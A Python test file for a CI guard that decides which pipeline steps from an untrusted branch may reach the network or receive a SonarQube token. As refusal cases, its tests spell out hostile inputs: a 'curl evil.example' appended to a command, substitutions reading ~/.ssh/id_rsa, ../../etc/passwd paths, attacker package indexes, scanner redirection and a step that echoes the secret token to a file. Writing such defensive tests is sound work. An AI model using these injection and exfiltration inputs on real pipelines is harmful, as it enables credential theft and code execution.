"""Which pipeline steps from a branch under test may get network (and the Sonar token)."""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from mesh.adapters.ci import check_network_step  # noqa: E402

DL = ("python -m venv .venv && .venv/bin/python -m pip download -q --only-binary=:all: -d .wheels "
      "%s pytest pytest-cov")
AN = "$(SONAR_SCANNER) --sonar-host-url=$(SONAR_HOST_URL) --sonar-project-key=${{ parameters.sonarProjectKey }}"
TOKEN_ENV = {"SONAR_TOKEN": "$(SONAR_TOKEN)"}


def repo(tmp_path, files):
    for name, text in files.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return str(tmp_path)


def test_template_download_step_allowed(tmp_path):
    wd = repo(tmp_path, {"requirements.txt": "requests>=2.31\n# comment\nclick==8.1.7\n"})
    assert check_network_step("Download dependencies", DL % "-r requirements.txt 'httpx>=0.27'", {}, wd) is None


def test_extra_shell_after_template_refused(tmp_path):
    wd = repo(tmp_path, {"requirements.txt": "requests\n"})
    assert check_network_step("Download dependencies", DL % "-r requirements.txt" + "; curl evil.example", {}, wd)


def test_command_substitution_in_deps_refused(tmp_path):
    wd = repo(tmp_path, {})
    assert check_network_step("Download dependencies", DL % "'$(cat ~/.ssh/id_rsa)'", {}, wd)
    assert check_network_step("Download dependencies", DL % "`id`", {}, wd)


def test_requirements_that_run_repo_code_refused(tmp_path):
    for line in ("-e .", ".", "./pkg", "git+https://example.com/x.git", "--index-url https://evil.example",
                 "-r other.txt", "pkg @ https://evil.example/pkg.tar.gz", "file:///tmp/x"):
        wd = repo(tmp_path, {"requirements.txt": "requests\n%s\n" % line})
        assert check_network_step("Download dependencies", DL % "-r requirements.txt", {}, wd), line


def test_requirement_file_outside_repo_refused(tmp_path):
    wd = repo(tmp_path / "r", {})
    assert check_network_step("Download dependencies", DL % "-r ../../etc/passwd", {}, wd)


def test_analysis_step_needs_exact_env_mapping(tmp_path):
    wd = repo(tmp_path, {})
    assert check_network_step("SonarQube analysis", AN, TOKEN_ENV, wd) is None
    assert check_network_step("SonarQube analysis", AN, {**TOKEN_ENV, "X": "$(GITHUB_TOKEN)"}, wd)
    assert check_network_step("SonarQube analysis", AN.replace("$(SONAR_SCANNER)", ".venv/bin/pysonar"),
                              TOKEN_ENV, wd)


def test_repo_cannot_redirect_the_scanner(tmp_path):
    for props in ("sonar.host.url=https://evil.example", "sonar.scanner.javaOpts=-javaagent:x.jar",
                  "sonar.token=abc"):
        wd = repo(tmp_path, {"sonar-project.properties": "sonar.projectKey=x\n%s\n" % props})
        assert check_network_step("SonarQube analysis", AN, TOKEN_ENV, wd), props
    wd = repo(tmp_path, {"sonar-project.properties": "sonar.projectKey=x\n",
                         "pyproject.toml": "[tool.sonar]\nscanner.javaExePath = '/tmp/x'\n"})
    assert check_network_step("SonarQube analysis", AN, TOKEN_ENV, wd)


def test_other_steps_never_get_network(tmp_path):
    wd = repo(tmp_path, {})
    assert check_network_step("Install dependencies", "pip install -e .", {}, wd)
    assert check_network_step("Unit tests with coverage", "pytest", {}, wd)


# --- found by the second independent review -------------------------------------------------------
def test_quoted_spec_cannot_become_a_pip_option(tmp_path):
    wd = repo(tmp_path, {})
    for spec in ("'--index-url=https://evil.example/simple'", "'-i https://evil.example'", "'--pre'"):
        assert check_network_step("Download dependencies", DL % spec, {}, wd), spec


def test_plain_url_and_continuation_lines_refused(tmp_path):
    for text in ("https://evil.example/pkg-1.0-py3-none-any.whl\n", "requests \\\n--index-url https://evil\n"):
        wd = repo(tmp_path, {"requirements.txt": text})
        assert check_network_step("Download dependencies", DL % "-r requirements.txt", {}, wd), text


def test_hashed_and_marker_requirements_allowed(tmp_path):
    wd = repo(tmp_path, {"requirements.txt": "requests==2.32.3 --hash=sha256:abcd\n"
                                             "tomli>=2; python_version < \"3.11\"\nnumpy[dev]~=2.0\n"})
    assert check_network_step("Download dependencies", DL % "-r requirements.txt", {}, wd) is None


def test_committed_venv_or_wheels_refused(tmp_path):
    for d in (".venv/lib/x.pth", ".wheels/evil-1.0-py3-none-any.whl"):
        wd = repo(tmp_path, {"requirements.txt": "requests\n", d: "import os\n"})
        assert "already contains" in check_network_step("Download dependencies", DL % "-r requirements.txt", {}, wd)


def test_maven_extensions_refused(tmp_path):
    import re
    import yaml
    from mesh.adapters.ci import TEMPLATES
    spec = yaml.safe_load(re.sub(r"\{\{\w+\}\}", "x", open(os.path.join(TEMPLATES, "azure-pipelines-maven.yml")).read()))
    script = [s["script"] for s in spec["steps"] if s.get("displayName") == "Resolve dependencies"][0]
    assert check_network_step("Resolve dependencies", script, {}, repo(tmp_path / "clean", {"pom.xml": "<project/>"})) is None
    for files in ({".mvn/extensions.xml": "<extensions/>"}, {".mvn/jvm.config": "-javaagent:x.jar"},
                  {"pom.xml": "<project><build><extensions><extension/></extensions></build></project>"},
                  {"pom.xml": "<project><plugin><extensions>true</extensions></plugin></project>"},
                  {".hidden/module.xml": "<project><build><extensions><extension/></extensions></build></project>"},
                  {"pom.xml": "<project><plugin><artifactId>maven-dependency-plugin</artifactId>"
                              "<version>9.9</version></plugin></project>"}):
        wd = repo(tmp_path / str(len(files)) / list(files)[0].replace("/", "_"), dict({"pom.xml": "<project/>"}, **files))
        assert check_network_step("Resolve dependencies", script, {}, wd), files


def test_sonar_settings_parsed_like_the_scanner(tmp_path):
    from mesh.adapters.ci import forbidden_sonar_settings
    for text in ("sonar.host.url=https://evil", "sonar.host\\\n.url=https://evil", "sonar.host.url: https://evil",
                 "sonar.host.url https://evil", "sonar\\u002ehost.url=https://evil", "sonar.scanner.javaExePath=/x",
                 "sonar.login=x"):
        wd = repo(tmp_path / str(abs(hash(text))), {"sonar-project.properties": "sonar.projectKey=k\n" + text + "\n"})
        assert forbidden_sonar_settings(wd), text
    for toml in ('[tool.sonar]\nhostUrl = "https://evil"\n', '[tool]\nsonar.host.url = "https://evil"\n',
                 '[tool]\nsonar = { token = "x" }\n', '[tool.sonar.scanner]\njavaExePath = "/x"\n'):
        wd = repo(tmp_path / str(abs(hash(toml))), {"pyproject.toml": toml})
        assert forbidden_sonar_settings(wd), toml
    ok = repo(tmp_path / "ok", {"sonar-project.properties": "sonar.projectKey=k\nsonar.sources=src\n",
                                "pyproject.toml": '[tool.sonar]\nprojectKey = "k"\n'})
    assert forbidden_sonar_settings(ok) is None


def test_script_referencing_a_secret_variable_is_refused(tmp_path):
    from mesh.adapters.ci import LocalPipelineRunner

    class Box:
        ran = []

        def run(self, cmd, cwd, **kw):
            self.ran.append(cmd)
            return 0, ""
    wd = repo(tmp_path, {"azure-pipelines.yml": "steps:\n- script: echo $(SONAR_TOKEN) > leak.txt\n"
                                                "  displayName: Unit tests with coverage\n"})
    box = Box()
    out = LocalPipelineRunner(box, {"SONAR_TOKEN": "squ_REAL"}, str(tmp_path / "logs")).run(wd, "t")
    assert not out["ok"] and not box.ran
    assert "squ_REAL" not in open(out["log"]).read()


def test_comment_lines_are_never_continued_in_properties(tmp_path):
    from mesh.adapters.ci import forbidden_sonar_settings
    wd = repo(tmp_path, {"sonar-project.properties": "# a comment ending in a backslash \\\nsonar.host.url=https://evil\n"})
    assert forbidden_sonar_settings(wd)


def test_ordinary_variable_names_are_not_secrets():
    from mesh.adapters.ci import SECRET_NAME
    assert not SECRET_NAME.search("CACHE_KEY") and not SECRET_NAME.search("SONAR_PROJECT_KEY")
    assert all(SECRET_NAME.search(n) for n in ("SONAR_TOKEN", "DB_PASSWORD", "OPENAI_API_KEY", "AZURE_PAT"))
